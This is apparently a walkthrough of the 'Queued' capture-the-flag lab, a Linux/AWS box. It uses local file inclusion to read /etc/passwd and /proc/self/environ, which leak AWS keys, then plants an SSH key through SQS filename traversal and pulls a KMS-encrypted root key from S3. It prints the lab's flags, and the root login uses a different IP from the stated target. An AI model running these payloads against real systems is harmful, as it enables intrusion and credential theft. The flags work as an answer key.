+++
title = "Queued - Walkthrough"
date = "2026-12-10"
author = "nvru"
description = "Walkthrough for the Queued lab (Medium Linux / AWS)."
tags = [
  "ctf",
  "walkthrough",
  "linux",
  "aws",
  "lfi",
  "sqs",
  "s3",
  "kms",
  "ssh",
  "cloud",
  "medium"
]
draft = false
+++

## Overview

- **Platform:** HackSmarter
- **OS:** Linux
- **Difficulty:** `Medium`
- **Target IP:** `98.91.188.215`

A small software development company hired you to test their web and cloud security posture. The goal was to obtain an initial foothold and escalate privileges within the EC2 instance running the application. Flags were planted within the EC2 instance and had to be retrieved to demonstrate impact.

---

## Enumeration

### Port Scanning

I checked the common ports first.

```bash
nmap -p 22,80,8080 -sC -sV 98.91.188.215 -Pn
```

```text
PORT     STATE    SERVICE VERSION
22/tcp   open     ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.20 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 42:90:b2:fc:b8:b0:10:56:ae:dd:88:a7:98:8c:8d:12 (ECDSA)
|_  256 32:3f:e6:3f:85:27:e3:3a:c5:c5:ee:fb:d2:ec:92:35 (ED25519)
80/tcp   filtered http
8080/tcp open     http    Werkzeug httpd 3.0.1 (Python 3.12.3)
|_http-title: Nyan CMS \xE2\x99\xA5 Home
|_http-server-header: Werkzeug/3.0.1 Python/3.12.3
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

![Nmap scan](/images/hsm/queued/01.png)

| Port | Service | Notes                                 |
| ---- | ------- | ------------------------------------- |
| 22   | SSH     | OpenSSH 9.6p1 Ubuntu                  |
| 80   | HTTP    | Filtered                              |
| 8080 | HTTP    | Werkzeug / Python 3.12.3 (`Nyan CMS`) |

---

## Web Enumeration

Port `8080` served a small CMS.

![Nyan CMS home](/images/hsm/queued/02.png)

The home page had an **Editor** button.

![Editor button](/images/hsm/queued/03.png)

The editor page showed a `Your Files` section.

![Your Files](/images/hsm/queued/04.png)

Clicking a file used a `file` parameter.

![File parameter](/images/hsm/queued/05.png)

The selected file content was rendered in the page.

![File content](/images/hsm/queued/06.png)

---

## LFI

The `file` parameter looked vulnerable to Local File Inclusion.

I tested `/etc/passwd` with path traversal.

```text
http://98.91.188.215:8080/editor?file=../../../../../etc/passwd
```

![LFI /etc/passwd traversal](/images/hsm/queued/07.png)

Traversal was not required; an absolute path also worked.

```text
http://98.91.188.215:8080/editor?file=/etc/passwd
```

![LFI /etc/passwd absolute](/images/hsm/queued/08.png)

Besides the default Ubuntu user, there was a local user named `gregor`.

![gregor user](/images/hsm/queued/09.png)

I checked the running process command line through `/proc`.

```text
http://98.91.188.215:8080/editor?file=/proc/self/cmdline
```

It confirmed the app was running as:

```text
/usr/bin/python3 /opt/nyan-cms/app.py
```

![Process cmdline](/images/hsm/queued/10.png)

---

## AWS Credentials

Since this was a cloud-hosted app, I also checked the process environment.

```text
http://98.91.188.215:8080/editor?file=/proc/self/environ
```

The environment exposed AWS credentials.

![AWS credentials in environ](/images/hsm/queued/11.png)

I configured a local AWS profile with the recovered keys.

```bash
aws configure --profile queued
```

```text
AWS Access Key ID [None]: REDACTED
AWS Secret Access Key [None]: REDACTED
Default region name [None]: us-east-1
Default output format [None]: json
```

![aws configure](/images/hsm/queued/12.png)

Sanity check:

```bash
aws sts get-caller-identity --profile queued | jq
```

![sts get-caller-identity](/images/hsm/queued/13.png)

---

## Cron Job / SQS Abuse

I continued enumerating local files through the LFI and found an interesting cron job.

```text
http://98.91.188.215:8080/editor?file=/etc/crontab
```

![crontab](/images/hsm/queued/14.png)

`/opt/report.sh` was running as `gregor` every minute.

```text
http://98.91.188.215:8080/editor?file=/opt/report.sh
```

![report.sh](/images/hsm/queued/15.png)

The script polls an SQS queue for messages. It expects a message body containing a `filename` and `content`, then writes the content to `/home/gregor/reports/<filename>`.

The important issue: it does not validate the filename. That means the path can be escaped from `/home/gregor/reports` to another location such as `/home/gregor/.ssh/authorized_keys`.

---

## Foothold as gregor

I generated an SSH key.

```bash
ssh-keygen -q -N '' -f queued
```

Then I sent a malicious SQS message that wrote my public key to `gregor`'s `authorized_keys`.

```bash
aws sqs send-message \
  --queue-url https://sqs.us-east-1.amazonaws.com/140910872877/reports \
  --message-body "filename=../.ssh/authorized_keys, content=$(cat queued.pub)" \
  --profile queued
```

![sqs send-message](/images/hsm/queued/16.png)

I checked the queue attributes to confirm the message was received.

```bash
aws sqs get-queue-attributes \
  --queue-url https://sqs.us-east-1.amazonaws.com/140910872877/reports \
  --attribute-names ApproximateNumberOfMessages \
  --profile queued
```

![queue attributes](/images/hsm/queued/17.png)

After processing, the message count dropped.

![queue processed](/images/hsm/queued/18.png)

I logged in over SSH as `gregor`.

```bash
ssh 98.91.188.215 -i queued -l gregor
```

![ssh as gregor](/images/hsm/queued/19.png)

![gregor shell](/images/hsm/queued/20.png)

---

## Post-Exploitation

I checked sudo permissions, but `gregor` needed a password.

![sudo -l](/images/hsm/queued/21.png)

There were no interesting group memberships.

![id/groups](/images/hsm/queued/22.png)

In `gregor`'s home directory there was an `.aws` directory.

![.aws directory](/images/hsm/queued/23.png)

It contained another set of AWS credentials.

![gregor aws credentials](/images/hsm/queued/24.png)

---

## S3 / KMS

With `gregor`'s AWS credentials, I enumerated S3 buckets.

```bash
aws s3 ls
```

There was a `backups` bucket.

![s3 ls](/images/hsm/queued/25.png)

Listing the bucket contents showed an encrypted file.

```bash
aws s3 ls s3://backups-7adfe596
```

![s3 bucket contents](/images/hsm/queued/26.png)

I downloaded `access.enc`.

```bash
aws s3 cp s3://backups-7adfe596/access.enc /tmp/key
```

![download access.enc](/images/hsm/queued/27.png)

![access.enc local](/images/hsm/queued/28.png)

I followed the [AWS KMS](https://docs.aws.amazon.com/kms/latest/developerguide/example_kms_Decrypt_section.html) decrypt documentation and decrypted the blob. The decrypted output was a private SSH key. Since there were no other useful local users besides the default Ubuntu user and root, the obvious target was `root`.

![kms decrypt / root key](/images/hsm/queued/29.png)

---

## Root

I used the decrypted key to log in as root.

```bash
ssh 184.195.161.190 -i root.ssh -l root
```

![ssh as root](/images/hsm/queued/30.png)

![root flag](/images/hsm/queued/31.png)

---

## Credentials / Artifacts

```text
REDACTED                                                        # AWS creds from /proc/self/environ
gregor                                                          # SSH access via injected authorized_keys
root                                                            # SSH access via KMS-decrypted private key
```

## Flags

```text
user:6455efc98c9902567ebaccc61dc17124
root:f33109e01d99d64775459d1dd41d593e
```

---

## Summary

An exposed Nyan CMS editor on port `8080` was vulnerable to Local File Inclusion, which allowed reading local files such as `/etc/passwd`, process command line, and process environment. The environment leaked AWS credentials. Local enumeration also revealed a cron job running `/opt/report.sh` as `gregor`; the script consumed SQS messages and wrote files using an unsanitized filename, allowing path traversal into `~/.ssh/authorized_keys`. After gaining SSH access as `gregor`, another set of AWS credentials led to an S3 backup containing a KMS-encrypted blob. Decrypting it revealed a root SSH key, giving full access to the instance.
